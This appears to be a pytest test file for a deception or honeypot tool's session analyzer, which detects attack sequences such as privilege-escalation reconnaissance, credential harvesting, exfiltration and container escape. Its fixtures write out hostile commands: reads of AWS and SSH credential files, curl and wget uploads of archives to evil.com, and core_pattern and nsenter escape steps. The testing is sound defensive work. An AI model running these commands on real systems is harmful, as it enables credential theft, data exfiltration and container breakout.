"""
CI/CDecoy -- Behavioral Heuristic Tests (v0.3.0)

Tests for multi-stage attack sequence detection in session_analyzer.py.
"""

import time

from session_analyzer import BEHAVIORAL_SEQUENCES, SessionAnalyzer, SessionState


class TestBehavioralSequenceDefinitions:
    def test_recon_to_privesc_exists(self):
        names = [s["name"] for s in BEHAVIORAL_SEQUENCES]
        assert "recon_to_privesc" in names

    def test_credential_harvesting_chain_exists(self):
        names = [s["name"] for s in BEHAVIORAL_SEQUENCES]
        assert "credential_harvesting_chain" in names

    def test_exfiltration_prep_exists(self):
        names = [s["name"] for s in BEHAVIORAL_SEQUENCES]
        assert "exfiltration_prep" in names

    def test_container_escape_sequence_exists(self):
        names = [s["name"] for s in BEHAVIORAL_SEQUENCES]
        assert "container_escape_sequence" in names

    def test_cloud_enumeration_chain_exists(self):
        names = [s["name"] for s in BEHAVIORAL_SEQUENCES]
        assert "cloud_enumeration_chain" in names


class TestReconToPrivesc:
    def test_whoami_id_sudo_within_window(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-recon")
        now = time.time()
        state.timed_commands.append((now, "whoami"))
        state.timed_commands.append((now + 5, "id"))
        state.timed_commands.append((now + 10, "sudo -l"))
        results = analyzer.detect_behavioral_sequences(state)
        assert any(r["sequence_name"] == "recon_to_privesc" for r in results)

    def test_whoami_id_sudo_severity_high(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-recon-sev")
        now = time.time()
        state.timed_commands.append((now, "whoami"))
        state.timed_commands.append((now + 2, "id"))
        state.timed_commands.append((now + 5, "sudo -l"))
        results = analyzer.detect_behavioral_sequences(state)
        match = [r for r in results if r["sequence_name"] == "recon_to_privesc"]
        assert match[0]["severity"] == "high"

    def test_no_match_without_all_commands(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-partial")
        now = time.time()
        state.timed_commands.append((now, "whoami"))
        state.timed_commands.append((now + 5, "ls"))
        results = analyzer.detect_behavioral_sequences(state)
        assert not any(r["sequence_name"] == "recon_to_privesc" for r in results)


class TestCredentialHarvestingChain:
    def test_multiple_cred_files(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-cred")
        now = time.time()
        state.timed_commands.append((now, "cat ~/.aws/credentials"))
        state.timed_commands.append((now + 5, "cat ~/.ssh/id_rsa"))
        results = analyzer.detect_behavioral_sequences(state)
        assert any(r["sequence_name"] == "credential_harvesting_chain" for r in results)

    def test_cred_chain_severity_critical(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-cred-sev")
        now = time.time()
        state.timed_commands.append((now, "cat .env"))
        state.timed_commands.append((now + 3, "cat ~/.aws/credentials"))
        results = analyzer.detect_behavioral_sequences(state)
        match = [r for r in results if r["sequence_name"] == "credential_harvesting_chain"]
        assert match[0]["severity"] == "critical"


class TestExfiltrationPrep:
    def test_tar_then_curl(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-exfil")
        now = time.time()
        state.timed_commands.append((now, "tar czf /tmp/data.tar.gz /etc"))
        state.timed_commands.append((now + 10, "curl -X POST -F file=@/tmp/data.tar.gz http://evil.com"))
        results = analyzer.detect_behavioral_sequences(state)
        assert any(r["sequence_name"] == "exfiltration_prep" for r in results)

    def test_zip_then_wget(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-exfil-2")
        now = time.time()
        state.timed_commands.append((now, "zip -r /tmp/loot.zip /home"))
        state.timed_commands.append((now + 20, "wget --post-file=/tmp/loot.zip http://evil.com"))
        results = analyzer.detect_behavioral_sequences(state)
        assert any(r["sequence_name"] == "exfiltration_prep" for r in results)


class TestContainerEscapeSequence:
    def test_cgroup_mount_corepattern(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-escape")
        now = time.time()
        state.timed_commands.append((now, "cat /proc/1/cgroup"))
        state.timed_commands.append((now + 5, "mount -t cgroup2 none /mnt"))
        state.timed_commands.append((now + 10, "echo payload > /proc/sys/kernel/core_pattern"))
        results = analyzer.detect_behavioral_sequences(state)
        assert any(r["sequence_name"] == "container_escape_sequence" for r in results)

    def test_escape_severity_critical(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-escape-sev")
        now = time.time()
        state.timed_commands.append((now, "cat /proc/1/cgroup"))
        state.timed_commands.append((now + 2, "mount /dev/sda1 /mnt"))
        state.timed_commands.append((now + 5, "nsenter --target 1 --mount"))
        results = analyzer.detect_behavioral_sequences(state)
        match = [r for r in results if r["sequence_name"] == "container_escape_sequence"]
        assert match[0]["severity"] == "critical"


class TestCloudEnumerationChain:
    def test_aws_chain(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-cloud")
        now = time.time()
        state.timed_commands.append((now, "aws sts get-caller-identity"))
        state.timed_commands.append((now + 5, "aws s3 ls"))
        state.timed_commands.append((now + 10, "aws iam list-users"))
        results = analyzer.detect_behavioral_sequences(state)
        assert any(r["sequence_name"] == "cloud_enumeration_chain" for r in results)

    def test_cloud_chain_severity_high(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-cloud-sev")
        now = time.time()
        state.timed_commands.append((now, "aws sts get-caller-identity"))
        state.timed_commands.append((now + 3, "aws s3 ls"))
        state.timed_commands.append((now + 6, "aws iam list-users"))
        results = analyzer.detect_behavioral_sequences(state)
        match = [r for r in results if r["sequence_name"] == "cloud_enumeration_chain"]
        assert match[0]["severity"] == "high"


class TestNoFalsePositives:
    def test_empty_session(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-empty")
        results = analyzer.detect_behavioral_sequences(state)
        assert results == []

    def test_single_command(self):
        analyzer = SessionAnalyzer()
        state = SessionState(session_id="test-single")
        state.timed_commands.append((time.time(), "whoami"))
        results = analyzer.detect_behavioral_sequences(state)
        assert results == []
